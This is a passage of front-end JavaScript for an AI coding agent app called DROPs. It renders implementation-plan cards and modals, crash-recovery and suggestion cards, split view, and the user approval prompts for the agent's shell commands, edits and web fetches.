    .map((el) => ({ title: el.querySelector('.ch-title').textContent, virtual: false, element: () => el }))] : [];
  toc.hidden = chapters.length < 2;
  if (toc.hidden) return;
  toc.innerHTML = '';
  const btn = h('button', 'toc-btn'); btn.innerHTML = icon('list', 'xs') + `<span>${chapters.length} chapters</span>`;
  const list = h('div', 'toc-list'); list.hidden = true;
  btn.onclick = (e) => { e.stopPropagation(); list.hidden = !list.hidden; };
  chapters.forEach((c, i) => {
    const it = h('button', 'toc-item');
    it.innerHTML = `<span class="toc-n">${i + 1}</span><span class="toc-t"></span>`;
    it.querySelector('.toc-t').textContent = c.title;
    it.onclick = () => {
      if (chatScrollView === v) setChatFollow(v, false);
      c.element()?.scrollIntoView({ behavior: c.virtual || reducedChatMotion.matches ? 'instant' : 'smooth', block: 'start' });
      list.hidden = true;
    };
    list.appendChild(it);
  });
  toc.append(btn, list);
  if (!tocOutsideBound) {
    tocOutsideBound = true;
    document.addEventListener('mousedown', (e) => {
      const l = $('#toc .toc-list');
      if (l && !l.hidden && !(/** @type {Element} */ (e.target)).closest('#toc')) l.hidden = true;
    });
    document.addEventListener('keydown', (e) => {
      const l = $('#toc .toc-list');
      if (e.key === 'Escape' && l && !l.hidden) l.hidden = true;
    });
  }
}

function isUserFollowUp(task) {
  return String(task.id || '').startsWith('follow-up-');
}

function planToMarkdown(plan) {
  if (plan?.markdown) return plan.markdown;
  const sections = [`# Implementation Plan\n\n## Goal\n${plan?.goal || ''}`];
  if (plan?.rationale) sections.push(`## Why This Plan (Rationale & Trade-offs)\n${plan.rationale}`);
  if (plan?.goalAlignment) sections.push(`## Goal Alignment & Completeness Check\n${plan.goalAlignment}`);
  if (plan?.architecture) sections.push(`## Architecture & Design\n${plan.architecture}`);
  if (plan?.files?.length) sections.push(`## Target Files\n${plan.files.map((f) => `- \`${f}\``).join('\n')}`);
  if (plan?.steps?.length) sections.push(`## Implementation Steps\n${plan.steps.map((s, i) => `${i + 1}. ${s}`).join('\n')}`);
  if (plan?.risks?.length) sections.push(`## Risks & Edge Cases\n${plan.risks.map((r) => `- ${r}`).join('\n')}`);
  if (plan?.verification) sections.push(`## Verification\n\`\`\`bash\n${plan.verification}\n\`\`\``);
  return sections.join('\n\n') + '\n';
}

let dismissPlanModal;
function openPlanModal(v, plan) {
  dismissPlanModal?.();
  const ov = h('div', 'overlay plan-overlay');
  const fileName = plan.fileName || 'implementation_plan.md';
  const metaText = `${(plan.steps || []).length} steps${plan.files?.length ? ` · ${plan.files.length} files` : ''}`;
  const modal = h('div', 'modal plan-modal');
  modal.setAttribute('role', 'dialog');
  modal.setAttribute('aria-modal', 'true');
  modal.setAttribute('aria-label', 'Implementation Plan');
  modal.innerHTML = `
    <div class="plan-modal-head">
      <div class="pm-title-wrap">
        <span class="pm-file-ic">${icon('file', 'sm')}</span>
        <div>
          <div class="pm-title t-mono"></div>
          <div class="pm-sub muted"></div>
        </div>
      </div>
      <div class="pm-acts">
        <button type="button" class="btn ghost sm pm-copy">Copy MD</button>
        <button type="button" class="btn ghost sm pm-refine">Refine</button>
        <button type="button" class="btn primary sm pm-proceed">Proceed</button>
        <button type="button" class="btn ghost sm icon pm-close" aria-label="Close plan">${icon('x', 'sm')}</button>
      </div>
    </div>
    <div class="plan-modal-body md"></div>
  `;
  $('.pm-title', modal).textContent = fileName;
  $('.pm-sub', modal).textContent = `Implementation Plan · ${metaText}`;
  const follows = (v.data.todos || []).filter(isUserFollowUp);
  const mdText = planToMarkdown(plan) + (follows.length
    ? '\n## Follow-up work\n\n' + follows.map((task) => `- [${task.status === 'completed' ? 'x' : ' '}] ${task.content}`).join('\n') : '');
  renderMd($('.plan-modal-body', modal), mdText, true, v.data.projectDir);

  ov.appendChild(modal);
  document.body.appendChild(ov);
  const release = typeof trapFocus === 'function' ? trapFocus(modal) : () => {};
  const onKey = (e) => { if (e.key === 'Escape') { e.stopPropagation(); close(); } };
  const close = () => {
    document.removeEventListener('keydown', onKey, true);
    ov.remove();
    release();
    if (dismissPlanModal === close) dismissPlanModal = null;
  };
  dismissPlanModal = close;
  document.addEventListener('keydown', onKey, true);
  ov.addEventListener('click', (e) => { if (e.target === ov) close(); });
  $('.pm-close', modal).onclick = (e) => { e.stopPropagation(); close(); };
  const copyBtn = $('.pm-copy', modal);
  copyBtn.onclick = async (e) => {
    e.stopPropagation();
    let ok = false;
    try { await navigator.clipboard.writeText(mdText); ok = true; } catch {
      try {
        const ta = document.createElement('textarea');
        ta.value = mdText;
        ta.style.cssText = 'position:fixed;left:-9999px;top:0';
        document.body.appendChild(ta);
        ta.select();
        ok = document.execCommand('copy');
        ta.remove();
      } catch { ok = false; }
    }
    if (ok) {
      copyBtn.textContent = 'Copied!';
      setTimeout(() => { if (copyBtn.isConnected) copyBtn.textContent = 'Copy MD'; }, 1400);
      toast('Copied Markdown plan');
    } else {
      toast('Could not copy');
    }
  };
  $('.pm-refine', modal).onclick = () => {
    close();
    const inp = $('#input');
    if (inp) { inp.value = 'Refine the plan: '; inp.focus(); }
  };
  $('.pm-proceed', modal).onclick = () => approveAndRunPlan(v, null, plan, close);
}

function renderPlanArtifact(v, plan) {
  if (!plan?.goal) return;
  const todos = v.data.todos || [];
  const tasks = Array.isArray(plan.tasks) && plan.tasks.length
    ? [...plan.tasks, ...todos.filter(isUserFollowUp)] : todos;
  const done = tasks.filter((t) => t.status === 'completed').length;
  const inProg = tasks.some((t) => t.status === 'in_progress');
  const blocked = tasks.filter((t) => t.status === 'blocked' || t.status === 'failed').length;
  const isExecutingOrDone = tasks.length > 0 && (inProg || done > 0 || blocked > 0);
  const allDone = tasks.length > 0 && done === tasks.length;

  const reuseExisting = v.planCard && v.planCard.isConnected && v._planCardGoal === plan.goal;
  const card = reuseExisting ? v.planCard : h('div', 'plan-artifact-card');
  const fileName = plan.fileName || 'implementation_plan.md';
  const metaText = tasks.length ? `${tasks.length} tasks${plan.files?.length ? ` · ${plan.files.length} files` : ''}`
    : `${(plan.steps || []).length} steps${plan.files?.length ? ` · ${plan.files.length} files` : ''}`;
  const updating = v.busy && tasks.some((task) => isUserFollowUp(task) && task.status === 'in_progress');
  const badgeText = updating ? `Updating Plan · ${done}/${tasks.length}` : blocked
    ? `Plan Blocked · ${done}/${tasks.length}`
    : allDone
      ? `Plan Completed · ${done}/${tasks.length}`
      : isExecutingOrDone
        ? `Executing Plan · ${done}/${tasks.length}`
        : 'Implementation Plan';
  const showActions = !isExecutingOrDone;

  card.innerHTML = `
    <div class="pa-head">
      <span class="pa-badge">${icon('list', 'xs')} ${esc(badgeText)}</span>
      ${showActions ? `<div class="pa-acts">
        <button type="button" class="btn ghost sm pa-refine">Refine</button>
        <button type="button" class="btn primary sm pa-proceed">Proceed</button>
      </div>` : ''}
    </div>
    ${isExecutingOrDone ? `<div class="pa-progress"><i style="width:${tasks.length ? Math.round((done / tasks.length) * 100) : 0}%"></i></div>` : ''}
    <button type="button" class="pa-md-link" title="Open formatted plan">
      <span class="pa-md-ic">${icon('file', 'sm')}</span>
      <span class="pa-md-name t-mono"></span>
      <span class="pa-md-meta muted"></span>
      <span class="pa-md-open">Open</span>
    </button>
    <div class="pa-goal-preview"></div>
    ${plan.warning ? `<div class="pa-warning muted"></div>` : ''}
  `;
  $('.pa-md-name', card).textContent = fileName;
  $('.pa-md-meta', card).textContent = metaText;
  $('.pa-goal-preview', card).textContent = plan.goal;
  if (plan.warning) $('.pa-warning', card).textContent = plan.warning;
  $('.pa-md-link', card).onclick = () => openPlanModal(v, plan);
  if (showActions) {
    $('.pa-refine', card).onclick = () => {
      const inp = $('#input');
      if (inp) { inp.value = 'Refine the plan: '; inp.focus(); }
    };
    $('.pa-proceed', card).onclick = () => approveAndRunPlan(v, null, plan);
  }
  if (!reuseExisting) {
    v.planCard = card;
    v._planCardGoal = plan.goal;
    place(v, card);
  }
}

function extractDocSummary(content, rel) {
  const lines = String(content || '').replace(/\r\n/g, '\n').split('\n');
  let title = '';
  const bodyParts = [];
  let inFence = false;
  for (const raw of lines) {
    const line = raw.trim();
    if (/^```/.test(line)) { inFence = !inFence; continue; }
    if (inFence || !line) continue;
    if (!title && /^#\s+(.+)/.test(line)) {
      title = line.replace(/^#\s+/, '').replace(/[`*_]/g, '').trim();
      continue;
    }
    const clean = line
      .replace(/^#{1,6}\s+/, '')
      .replace(/^[-*+]\s+/, '')
      .replace(/^\d+\.\s+/, '')
      .replace(/\[([^\]]+)\]\([^)]+\)/g, '$1')
      .replace(/[`*_~>#]/g, '')
      .trim();
    if (clean) bodyParts.push(clean);
    if (bodyParts.join(' ').length >= 220) break;
  }
  const fallbackName = (rel || 'document.md').split('/').pop().replace(/\.(md|markdown|mdx)$/i, '').replace(/[_-]+/g, ' ');
  return {
    title: title || fallbackName,
    snippet: bodyParts.join(' ').slice(0, 200),
  };
}

function renderCrashRecoveryBanner(v) {
  v?.el?.querySelectorAll('.crash-recovery-banner')?.forEach((x) => x.remove());
  const ar = v?.data?.activeRun;
  if (!v || !ar || ar.status !== 'running' || v.busy) return;
  const ban = h('div', 'crash-recovery-banner');
  const doneCount = Array.isArray(ar.completedTools) ? ar.completedTools.length : 0;
  const approvals = Object.values(ar.approvals || {});
  ban.innerHTML = `
    <div class="crb-body">
      <strong>Previous run interrupted mid-turn</strong>
      <span class="muted">Task: "${esc((ar.userText || '').slice(0, 100))}" (${doneCount} tool step${doneCount === 1 ? '' : 's'} completed)</span>
      ${approvals.length ? `<span class="muted">Approval expired when the app stopped: ${esc(approvals[0].summary || approvals[0].title)}. Resume to let DROPs request approval again.</span>` : ''}
    </div>
    <div class="crb-acts">
      <button type="button" class="btn primary sm crb-resume">Resume</button>
      <button type="button" class="btn ghost sm crb-dismiss">Dismiss</button>
    </div>
  `;
  $('.crb-resume', ban).onclick = async () => {
    ban.remove();
    v.data.activeRun = null;
    await api?.clearActiveRun?.(v.id).catch(() => {});
    const summary = (ar.completedTools || []).map((t) => `- ${t.name}${t.summary ? `: ${t.summary}` : ''}`).join('\n');
    sendText(`Resume the interrupted task: "${ar.userText || ''}".${summary ? `\nCompleted before interruption:\n${summary}` : ''}`);
  };
  $('.crb-dismiss', ban).onclick = async () => {
    ban.remove();
    v.data.activeRun = null;
    await api?.clearActiveRun?.(v.id).catch(() => {});
  };
  v.el.prepend(ban);
}

function renderGhostPrediction(v, pred) {
  v?.el?.querySelectorAll('.ghost-predict-card')?.forEach((x) => x.remove());
  if (!v || !pred?.task) return;
  const card = h('div', 'ghost-predict-card');
  card.tabIndex = 0;
  const pct = Math.round((Number(pred.confidence) || 0) * 100);
  const why = (pred.rationale || [])[0] || 'Predicted next step from session context';
  card.innerHTML = `
    <div class="gp-head">
      <span class="gp-badge">${icon('sparkles', 'xs')} Suggested next</span>
      <span class="gp-conf" title="">${pct}%</span>
      <div class="gp-acts">
        <button type="button" class="btn primary sm gp-accept">${icon('play', 'xs')} Run</button>
        <button type="button" class="btn ghost sm gp-edit" title="Edit in composer">Edit</button>
        <button type="button" class="icon-btn gp-dismiss" title="Dismiss (Esc)" aria-label="Dismiss suggestion">${icon('x', 'xs')}</button>
      </div>
    </div>
    <div class="gp-task"></div>
  `;
  $('.gp-conf', card).title = why;
  $('.gp-task', card).textContent = pred.task;
  const dismiss = async () => {
    card.remove();
    await api?.predictOutcome?.(S.project, { sessionId: v.id, predictionId: pred.id, patternId: pred.patternId, outcome: 'dismissed' }).catch(() => {});
  };
  $('.gp-accept', card).onclick = async () => {
    card.remove();
    await api?.predictOutcome?.(S.project, { sessionId: v.id, predictionId: pred.id, patternId: pred.patternId, outcome: 'accepted' }).catch(() => {});
    sendText(pred.task);
  };
  $('.gp-edit', card).onclick = async () => {
    card.remove();
    await api?.predictOutcome?.(S.project, { sessionId: v.id, predictionId: pred.id, patternId: pred.patternId, outcome: 'edited' }).catch(() => {});
    const inp = $('#input');
    if (inp) { inp.value = pred.task; autosize?.(); updateComposer?.(); inp.focus(); }
  };
  $('.gp-dismiss', card).onclick = dismiss;
  card.onkeydown = (e) => { if (e.key === 'Escape') { e.preventDefault(); dismiss(); } };
  place(v, card);
}

function renderDocArtifact(v, info) {
  if (!info?.path) return;
  const rel = String(info.path).replace(/\\/g, '/').replace(/^\.\//, '');
  v._docCards = v._docCards || new Map();
  let card = v._docCards.get(rel);
  const isNew = !!info.isNew;
  const added = Number(info.added) || 0;
  const removed = Number(info.removed) || 0;
  if (!card) {
    card = h('div', 'doc-artifact-card');
    card.setAttribute('role', 'button');
    card.tabIndex = 0;
    card.innerHTML = `
      <div class="doc-art-head">
        <span class="doc-art-ic">${icon('file', 'sm')}</span>
        <span class="doc-art-title"></span>
        <span class="doc-art-badge"></span>
        <span class="doc-art-open">Open</span>
      </div>
      <div class="doc-art-path t-mono"></div>
      <div class="doc-art-snippet" hidden></div>
    `;
    const openDoc = () => Editor?.openFile?.(rel, 0, { preview: true });
    card.onclick = openDoc;
    card.onkeydown = (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); openDoc(); } };
    v._docCards.set(rel, card);
    place(v, card);
  }
  const fileName = rel.split('/').pop();
  const titleEl = $('.doc-art-title', card);
  if (!card.dataset.hasHeading) titleEl.textContent = fileName;
  $('.doc-art-path', card).textContent = rel;
  const badge = $('.doc-art-badge', card);
  badge.textContent = isNew ? 'Created' : (added || removed ? `+${added} -${removed}` : 'Updated');
  badge.classList.toggle('is-new', isNew);

  if (S.project && typeof api?.readFile === 'function') {
    api.readFile(S.project, rel).then((r) => {
      if (!r || r.content == null || !document.body.contains(card)) return;
      const { title, snippet } = extractDocSummary(r.content, rel);
      if (title) {
        titleEl.textContent = title;
        card.dataset.hasHeading = '1';
      }
      const snipEl = $('.doc-art-snippet', card);
      if (snippet) {
        snipEl.textContent = snippet;
        snipEl.hidden = false;
      }
    }).catch(() => {});
  }
}

// ---------- live browser pane (moved to browser-pane.js) ----------

// ---------- split view: a second session beside the current one ----------
function setSplit(id) {
  S.split = id && id !== S.current ? id : null;
  showCurrent();
  toast(S.split ? 'Split view: click the right side to work there' : 'Split view closed');
}
async function openSplitPicker() {
  const others = S.sessions.filter((s) => s.id !== S.current).slice(0, 12);
  if (!others.length) { toast('Open another session first'); return; }
  const o = h('div', 'overlay center');
  const m = h('div', 'modal'); m.style.width = 'min(440px, 92vw)';
  m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
  m.innerHTML = `<div class="modal-head"><h2>Show beside this session</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div>`;
  const list = h('div', 'split-list');
  let release = () => { };
  const close = () => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); close(); } };
  document.addEventListener('keydown', onEsc, true);
  $('.modal-close', m).onclick = close;
  for (const s of others) {
    const live = S.views.get(s.id)?.data;
    const b = h('button', 'btn ghost split-item');
    b.innerHTML = `<span class="grow" style="overflow:hidden;text-overflow:ellipsis;white-space:nowrap"></span><span class="muted" style="font-size:12px"></span>`;
    $('.grow', b).textContent = live?.title || s.title || 'Untitled session';
    $('.muted', b).textContent = timeAgo(live?.updated || s.updated);
    b.onclick = async () => { close(); if (!S.views.get(s.id)) { const data = await api.loadSession(s.id); if (data) makeView(data); } setSplit(s.id); };
    list.appendChild(b);
  }
  m.appendChild(list);
  o.appendChild(m); o.onclick = (e) => { if (e.target === o) close(); };
  document.body.appendChild(o);
  release = trapFocus(m);
  list.querySelector('button')?.focus();
}

function openPlanPreviewModal(v, box) {
  const plan = v.data.plan;
  const bg = h('div', 'overlay center');
  bg.style.zIndex = '1300';
  const mod = h('div', 'modal');
  mod.style.width = 'min(700px, 94vw)';
  const mh = h('div', 'modal-head');
  mh.append(h('h2', '', 'Implementation Plan'));
  const cl = h('button', 'icon-btn modal-close');
  cl.innerHTML = icon('x');
  const closeModal = () => {
    document.removeEventListener('keydown', onEsc);
    bg.remove();
  };
  const onEsc = (e) => { if (e.key === 'Escape') { e.stopPropagation(); closeModal(); } };
  document.addEventListener('keydown', onEsc);
  cl.onclick = closeModal;
  mh.append(cl);
  const body = h('div', 'modal-body');
  body.style.cssText = 'max-height:68vh;overflow:auto;padding:16px;display:flex;flex-direction:column;gap:10px';
  if (plan) {
    if (plan.goal) { const p = h('div', ''); p.innerHTML = `<strong>Goal:</strong> ${esc(plan.goal)}`; body.append(p); }
    if (plan.rationale) { const p = h('div', 'muted'); p.innerHTML = `<strong>Why:</strong> ${esc(plan.rationale)}`; body.append(p); }
    if (Array.isArray(plan.files) && plan.files.length) {
      const f = h('div', 'muted'); f.textContent = `Files: ${plan.files.join(', ')}`; body.append(f);
    }
    if (Array.isArray(plan.steps) && plan.steps.length) {
      const ul = h('ol', '');
      ul.style.cssText = 'margin:4px 0;padding-left:20px;display:flex;flex-direction:column;gap:4px';
      for (const s of plan.steps) ul.append(h('li', '', typeof s === 'string' ? s : (s.title || s.description || JSON.stringify(s))));
      body.append(ul);
    }
    if (Array.isArray(plan.verification) && plan.verification.length) {
      const vr = h('div', 'muted'); vr.textContent = `Verify: ${plan.verification.join(' · ')}`; body.append(vr);
    }
  } else {
    const last = [...(v.data.messages || [])].reverse().find((m) => m.role === 'assistant');
    const txt = (last?.content || []).filter((b) => b.type === 'text').map((b) => b.text).join('\n\n').trim();
    const pre = h('div', 'md');
    renderMd(pre, txt || 'No structured plan saved yet — see the assistant message above.', true);
    body.append(pre);
  }
  const foot = h('div', '');
  foot.style.cssText = 'display:flex;justify-content:flex-end;gap:8px;padding:0 16px 14px';
  const rej = h('button', 'btn ghost sm', 'Reject');
  rej.onclick = async () => {
    await api?.revokeSpec?.(v.id).catch(() => {});
    v.data.specApproved = false;
    box?.remove();
    bg.remove();
    toast('Plan rejected — tell DROPs what to change');
  };
  const go = h('button', 'btn primary sm');
  go.innerHTML = icon('play', 'xs') + 'Approve & execute';
  go.onclick = async () => {
    bg.remove();
    await approveAndRunPlan(v, box);
  };
  foot.append(rej, go);
  mod.append(mh, body, foot);
  bg.append(mod);
  bg.onclick = (e) => { if (e.target === bg) closeModal(); };
  document.body.appendChild(bg);
}

async function approveAndRunPlan(v, box, plan = v.data.plan, onApproved) {
  if (S.current !== v.id || v.data.plan?.updated !== plan?.updated) {
    toast('Open the current plan to proceed.');
    return;
  }
  if (v.busy || v.approvingPlan) {
    toast('Wait for the current turn to finish before proceeding.');
    return;
  }
  const model = currentOpts().model;
  const local = /^(ollama|lmstudio):/.test(model) || (model === 'auto' && (S.settings.ollamaEnabled || S.settings.lmstudioEnabled));
  if (!S.settings.hasKey && !local) {
    toast('Add an API key or select a local model before proceeding.');
    return;
  }
  v.approvingPlan = true;
  try {
    const res = await api.approveSpec(v.id, plan?.updated);
    if (!res?.ok) {
      toast(res?.error || 'Could not approve the plan.');
      return;
    }
    v.data.specApproved = true;
    v.data.specApprovedHash = res.specApprovedHash;
    if (S.current !== v.id || v.busy) return;
    if (['plan', 'spec'].includes(currentOpts().mode)) { setMode('auto-edit'); persistOpts(); }
    box?.remove();
    onApproved?.();
    await doSend(v, 'The plan is approved. Implement it now step by step, keep the todo list updated, and verify everything at the end.', []);
  } catch (error) {
    toast(error?.message || 'Could not proceed with the plan.');
  } finally {
    v.approvingPlan = false;
  }
}

function maybePlanCta(v) {
  v.el.querySelector('.plan-cta')?.remove();
  const last = v.data.messages[v.data.messages.length - 1];
  if (v.data.mode !== 'plan' || !last || last.role !== 'assistant' || v.busy) return;
  const box = h('div', 'plan-cta');
  const label = v.data.plan?.goal ? `Plan ready: ${v.data.plan.goal.slice(0, 90)}` : 'Plan ready. Review, approve, or reject before DROPs edits files.';
  box.innerHTML = `${icon('list', 'sm')}<span class="grow"></span>`;
  $('.grow', box).textContent = label;
  const viewBtn = h('button', 'btn ghost sm', 'View plan');
  viewBtn.onclick = () => openPlanPreviewModal(v, box);
  const rejBtn = h('button', 'btn ghost sm', 'Reject');
  rejBtn.onclick = async () => {
    await api?.revokeSpec?.(v.id).catch(() => {});
    v.data.specApproved = false;
    box.remove();
    toast('Plan rejected — tell DROPs what to change');
  };
  const go = h('button', 'btn primary sm'); go.innerHTML = icon('play', 'xs') + 'Approve & execute';
  go.onclick = () => approveAndRunPlan(v, box);
  box.append(viewBtn, rejBtn, go);
  place(v, box);
}

function renderApprovalDock() {
  const dock = $('#approvalDock');
  if (!dock) return;
  const v = currentView();
  dock.innerHTML = '';
  const items = v?.pendingPrompts;
  if (!v || !items?.length || S.lens === 'mission') {
    dock.hidden = true;
    return;
  }
  dock.hidden = false;
  for (const it of items) dock.appendChild(it.el);
}

function notifyDesktop(title, body, sessionId = null, silent = false, replyable = false) {
  return api.showNotification(title, body, sessionId, silent, replyable).catch(() => {});
}

function pushPendingPrompt(v, item) {
  v.pendingPrompts = v.pendingPrompts || [];
  v.pendingPrompts = v.pendingPrompts.filter((x) => x.toolId !== item.toolId);
  v.pendingPrompts.push(item);
  if (S.current === v.id) renderApprovalDock();
}

function removePendingPrompt(v, toolId) {
  if (!v) return;
  if (v.pendingPrompts?.length) {
    v.pendingPrompts = v.pendingPrompts.filter((x) => {
      if (x.toolId === toolId) { x.el.remove(); return false; }
      return true;
    });
  }
  v.tools.get(toolId)?.el.querySelector('.perm')?.remove();
  if (S.current === v.id) renderApprovalDock();
}

// The agent asked the user a question (ask_user): option buttons plus a free-text answer.
function showQuestion(v, ev) {
  let c = v.tools.get(ev.toolId);
  if (!c) c = toolCard(v, ev.toolId, 'ask_user', v.group);
  c.setStatus('waiting'); c.collapse(false);
  v.waiting.add(ev.toolId);
  Panels.markSession(v);
  setWorking(v, false);
  const p = h('div', 'perm question');
  p.innerHTML = '<div class="q"><span class="q-label">Question</span><span class="q-t"></span></div>';
  $('.q-t', p).textContent = ev.question;
  const opts = h('div', 'q-opts');
  const btns = h('div', 'btns');
  const answer = (text) => {
    api.permission(v.id, ev.reqId, text ? 'answer' : 'skip', text || '');
    removePendingPrompt(v, ev.toolId);
    v.waiting.delete(ev.toolId); Panels.markSession(v);
    c.setStatus('running'); setWorking(v, true, 'Working');
  };
  const selected = new Set();
  for (const o of ev.options || []) {
    const b = h('button', 'q-opt');
    b.textContent = o;
    b.onclick = () => {
      if (ev.multiSelect) {
        if (selected.has(o)) selected.delete(o); else selected.add(o);
        b.classList.toggle('selected', selected.has(o));
      } else answer(o);
    };
    opts.appendChild(b);
  }
  const fb = h('input'); fb.placeholder = ev.options?.length ? 'Or type your own answer…' : 'Type your answer…';
  const submit = () => {
    const parts = [...selected, fb.value.trim()].filter(Boolean);
    if (parts.length) answer(parts.join(', '));
  };
  fb.onkeydown = (e) => { if (e.key === 'Enter') submit(); };
  const send = h('button', 'btn sm primary', 'Answer'); send.onclick = submit;
  const skip = h('button', 'btn sm ghost', 'Skip'); skip.title = 'Let the agent decide'; skip.onclick = () => answer('');
  btns.append(skip, send);
  if (opts.children.length) p.appendChild(opts);
  p.append(fb, btns);
  pushPendingPrompt(v, { el: p, toolId: ev.toolId, reqId: ev.reqId, kind: 'question' });
  autoScroll(v);
  if (S.current === v.id && v.scroll.following) (opts.firstChild || fb).focus({ preventScroll: true });
  if (S.current !== v.id) toast(`“${v.data.title}” has a question for you`);
  notifyDesktop('DROPs has a question', `${v.data.title}: ${ev.question}`, v.id);
}
function showPermission(v, ev) {
  let c = v.tools.get(ev.toolId);
  if (!c) c = toolCard(v, ev.toolId, ev.name, v.group);
  c.setStatus('waiting'); c.collapse(false);
  v.waiting.add(ev.toolId);
  Panels.markSession(v);
  setWorking(v, false);
  const p = h('div', 'perm');
  const copy = ev.approval || { title: ev.kind === 'shell' ? 'Run a command?' : 'Let DROPs continue?',
    description: 'Review the action before allowing it.', target: ev.kind === 'shell' ? '' : ev.summary,
    caution: ev.dangerous ? 'This action can make changes that are hard to undo.' : '' };
  p.classList.toggle('risky', !!ev.dangerous);
  const question = h('div', 'q');
  question.append(h('span', 'q-t', copy.title), h('span', 'perm-summary', copy.description));
  if (copy.target) question.appendChild(h('span', 'perm-target', copy.target));
  if (v.data.projectDir) question.appendChild(h('span', 'q-label', `${copy.projectLabel || 'Project'}: ${baseName(v.data.projectDir)}`));
  p.appendChild(question);
  if (copy.caution) {
    const warning = h('div', 'perm-note');
    warning.innerHTML = icon('alert', 'xs');
    warning.appendChild(h('span', '', copy.caution)); p.appendChild(warning);
  }
  const command = ev.commandPreview ?? (ev.kind === 'shell' ? ev.input?.command : '');
  if (command) {
    const details = h('details', 'perm-details');
    details.append(h('summary', '', copy.details || 'Show exact command'), h('code', 'perm-cmd', String(command).trim()));
    p.appendChild(details);
  }
  const btns = h('div', 'btns');
  const allow = h('button', 'btn primary sm', copy.allow || 'Allow');
  const alwaysPrefix = (!ev.dangerous && ev.kind === 'shell' && ev.commandPrefix) ? h('button', 'btn sm', 'Allow this command next time') : null;
  const always = h('button', 'btn sm', ev.kind === 'edit' ? 'Allow all edits' : ev.kind === 'mcp' ? 'Always allow this server' : ev.kind === 'fetch' ? 'Always allow this site' : ev.kind === 'search' ? 'Always allow web search' : 'Allow all commands');
  const fb = h('input'); fb.placeholder = 'Or tell DROPs what to do instead…';
  const deny = h('button', 'btn sm', copy.deny || 'Deny');
  const instruct = h('button', 'btn sm', 'Tell DROPs instead');
  instruct.hidden = true;
  fb.oninput = () => { instruct.hidden = !fb.value.trim(); };
  let submitting = false;
  const answer = async (decision) => {
    if (submitting) return;
    submitting = true;
    try {
      const ok = await api.permission(v.id, ev.reqId, decision, fb.value.trim());
      if (ok === false) toast('That approval is no longer pending.');
      removePendingPrompt(v, ev.toolId);
      v.waiting.delete(ev.toolId);
      Panels.markSession(v);
    } catch (error) {
      toast(error.message || 'Could not send approval. Try again.');
    } finally { submitting = false; }
  };
  allow.onclick = () => answer('allow');
  if (alwaysPrefix) alwaysPrefix.onclick = () => answer('always-prefix');
  always.onclick = () => answer('always');
  deny.onclick = () => answer('deny');
  instruct.onclick = () => answer('deny');
  p.addEventListener('keydown', (e) => {
    if (e.key === 'Enter' && !e.isComposing && (e.target === fb || !e.target.closest('button, summary'))) {
      e.preventDefault();
      e.stopPropagation();
    }
  });
  always.hidden = true;
  btns.append(deny, instruct, always, ...(alwaysPrefix ? [alwaysPrefix] : []), allow);
  p.append(fb, btns);
  pushPendingPrompt(v, { el: p, toolId: ev.toolId, reqId: ev.reqId, kind: 'permission' });
  autoScroll(v);
  if (S.current === v.id && v.scroll.following && !$('#input').value) {
    const title = $('.q-t', p);
    title.tabIndex = -1;
    title.focus({ preventScroll: true });
  }
  if (S.current !== v.id) {
    showBgApprovalCard(v, ev, copy.title, answer);
  }
  notifyDesktop(copy.notification || 'DROPs needs your approval', `${copy.title} ${v.data.title}`, v.id);
}

function getBgNotifyStack() {
  let stack = $('#bgNotifyStack');
  if (!stack) {
    stack = h('div', 'bg-notify-stack');
    stack.id = 'bgNotifyStack';
    document.body.appendChild(stack);
  }
  return stack;
}

function showBgApprovalCard(v, ev, title, answer) {
  const stack = getBgNotifyStack();
  const card = h('div', 'bg-notify-card bg-approval');
  card.dataset.reqId = ev.reqId;
  card.innerHTML = `
    <div class="bg-notify-head">
      <span class="task-status-pill running">Background approval</span>
      <span class="bg-notify-title"></span>
    </div>
    <div class="bg-notify-summary"></div>
    <div class="bg-notify-actions">
      <button type="button" class="btn sm ghost bg-deny">Deny</button>
      <button type="button" class="btn sm ghost bg-open">Open</button>
      <button type="button" class="btn sm primary bg-allow">Allow</button>
    </div>
  `;
  $('.bg-notify-summary', card).textContent = title;
  $('.bg-notify-title', card).textContent = v.data?.title || 'Background task';
  $('.bg-allow', card).onclick = () => { card.remove(); answer('allow'); };
  $('.bg-deny', card).onclick = () => { card.remove(); answer('deny'); };
  $('.bg-open', card).onclick = () => { openSession(v.id); };
  stack.appendChild(card);
}

function showBgDoneCard(ev) {
  const stack = getBgNotifyStack();
  const card = h('div', 'bg-notify-card bg-done');
  const ok = ev.status === 'completed';
  card.innerHTML = `
    <div class="bg-notify-head">
      <span class="task-status-pill ${ok ? 'completed' : 'failed'}">${ok ? 'Background done' : esc(ev.status || 'Ended')}</span>
      <span class="bg-notify-title"></span>
    </div>
    <div class="bg-notify-summary"></div>
    <div class="bg-notify-actions">
      <button type="button" class="btn sm ghost bg-dismiss">Dismiss</button>
      <button type="button" class="btn sm primary bg-open">Open</button>
    </div>
  `;
  $('.bg-notify-title', card).textContent = ev.title || 'Background job';
  $('.bg-notify-summary', card).textContent = ev.summary || ev.error || 'Finished.';
  $('.bg-dismiss', card).onclick = () => card.remove();
  $('.bg-open', card).onclick = () => { card.remove(); openSession(ev.sessionId); };
  stack.appendChild(card);
}

// ---------- sessions ----------
async function openSession(id) {
  let v = S.views.get(id);
  if (!v) {
    const data = await api.loadSession(id);
    if (!data) return;
    if (data.projectDir !== S.project) await setProject(data.projectDir, true);
    v = makeView(data);
  } else if (v.data.projectDir !== S.project) await setProject(v.data.projectDir, true);
  S.current = id;
  S.unread?.delete(id);
  if (S.lens === 'mission') setLens('default');
  showCurrent();
  Panels.renderSessions(false);
}
async function newSession() {
  if (!S.project) { const p = await api.openProject(); if (!p) return; await setProject(p); }
  const o = currentOpts();
  const data = await api.newSession(S.project, { model: usableModel(o.model || S.settings.defaultModel), effort: o.effort, mode: o.mode });
  const v = makeView(data);
  S.current = v.id;
  showCurrent();
  Panels.renderSessions();
  $('#input').focus();
}
function showCurrent() {
  const v = currentView();
  syncComposerDraft(v);
  const side = S.split && S.split !== S.current ? S.views.get(S.split) : null;
  if (!side) S.split = null;
  $('#threads').classList.toggle('split', !!side);
  for (const x of S.views.values()) {
    x.el.hidden = x !== v && x !== side;
    x.el.classList.toggle('split-side', x === side);
    x.el.classList.toggle('split-main', !!side && x === v);
